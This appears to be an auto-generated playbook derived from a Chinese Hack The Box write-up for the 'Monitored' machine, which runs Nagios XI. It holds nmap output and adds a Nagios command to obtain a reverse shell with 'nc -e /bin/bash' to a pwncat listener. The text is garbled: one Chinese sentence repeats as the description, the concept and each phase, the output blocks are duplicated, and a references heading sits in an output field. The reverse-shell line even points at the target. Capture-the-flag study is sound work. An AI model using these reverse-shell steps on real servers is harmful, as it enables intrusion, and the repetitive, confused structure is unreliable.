# Monitored

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A7D87BC5895D052D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Monitored/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Monitored/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** medium

## Description

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

## Concept

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

## Objective

Reproduce the documented solution for Monitored and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap 信息搜集
- 探测 web 服务
- 登陆后利用
- 登陆后利用 (command 2)

## Tools

nmap, netcat

## Phases

### analysis: nmap 信息搜集

并且通过 UDP 扫描，发现 SNMP（161）也在运行

```bash
Nmap scan report for {target_ip}
Host is up (0.13s latency).
Not shown: 65530 closed tcp ports (reset)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 61e2e7b41b5d46dc3b2f9138e66dc5ff (RSA)
|   256 2973c5a58daa3f60a94aa3e59f675c93 (ECDSA)
|_  256 6d7af9eb8e45c2026ad58d4db3a3376f (ED25519)
80/tcp   open  http       Apache httpd 2.4.56
|_http-title: Did not follow redirect to https://nagios.monitored.htb/
|_http-server-header: Apache/2.4.56 (Debian)
389/tcp  open  ldap       OpenLDAP 2.2.X - 2.3.X
443/tcp  open  ssl/http   Apache httpd 2.4.56 ((Debian))
|_http-title: Nagios XI
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=nagios.monitored.htb/organizationName=Monitored/stateOrProvinceName=Dorset/countryName=UK
| Not valid before: 2023-11-11T21:46:55
|_Not valid after:  2297-08-25T21:46:55
|_http-server-header: Apache/2.4.56 (Debian)
| tls-alpn:
|_  http/1.1
5667/tcp open  tcpwrapped
```

### analysis: 探测 web 服务

添加 hosts 记录 尝试直接访问

Documented artifact:
{target_ip} nagios.monitored.htb

### analysis: 登陆后利用

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

Documented artifact:
Configure ->  Commands ->  Add New

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored]
└──╼ $pwncat-cs -lp 9999
[13:07:28] Welcome to pwncat 🐈!                                                                                                                                                                                            __main__.py:164
[13:14:12] received connection from {target_ip}:53958                                                                                                                                                                           bind.py:84
[13:14:14] 0.0.0.0:9999: normalizing shell path                                                                                                                                                                              manager.py:957
[13:14:16] {target_ip}:53958: registered new host w/ db

### analysis: 登陆后利用 (command 2)

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

```bash
nc -e /bin/bash {target_ip} 9999
```

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored]
└──╼ $pwncat-cs -lp 9999
[13:07:28] Welcome to pwncat 🐈!                                                                                                                                                                                            __main__.py:164
[13:14:12] received connection from {target_ip}:53958                                                                                                                                                                           bind.py:84
[13:14:14] 0.0.0.0:9999: normalizing shell path                                                                                                                                                                              manager.py:957
[13:14:16] {target_ip}:53958: registered new host w/ db

### analysis: 登陆后利用 (command 3)

加上一个反向 shell 的命令 :::note 建议使用 netcat 进行反向 shell，直接 bash -c 不知道为什么没有成功 ::: 执行 Run Check Command 成功得到反弹shell

Documented artifact:
Monitoring -> Services -> Add New

**Expected:** ┌─[randark@randark-Parrot]─[~/tmp/Hackthebox-Monitored]
└──╼ $pwncat-cs -lp 9999
[13:07:28] Welcome to pwncat 🐈!                                                                                                                                                                                            __main__.py:164
[13:14:12] received connection from {target_ip}:53958                                                                                                                                                                           bind.py:84
[13:14:14] 0.0.0.0:9999: normalizing shell path                                                                                                                                                                              manager.py:957
[13:14:16] {target_ip}:53958: registered new host w/ db

### analysis: 提权探测

Matching Defaults entries for nagios on localhost: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin User nagios may run the following commands on localhost: (root) NOPASSWD: /etc/init.d/nagios start (root) NOPASSWD: /etc/init.d/nagios stop (root) NOPASSWD: /etc/init.d/nagios restart (root) NOPASSWD: /etc/init.d/nagios reload (root) NOPASSWD: /etc/init.d/nagios status (root) NOPASSWD: /etc/init.d/nagios checkconfig (root) NOPASSWD: /etc/init.d

**Expected:** ## 参考

[Acters/Monitored.sh - Github Gist](https://gist.github.com/Acters/058b0421dba28860afd5559db6a7afee)

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Monitored/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Monitored/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
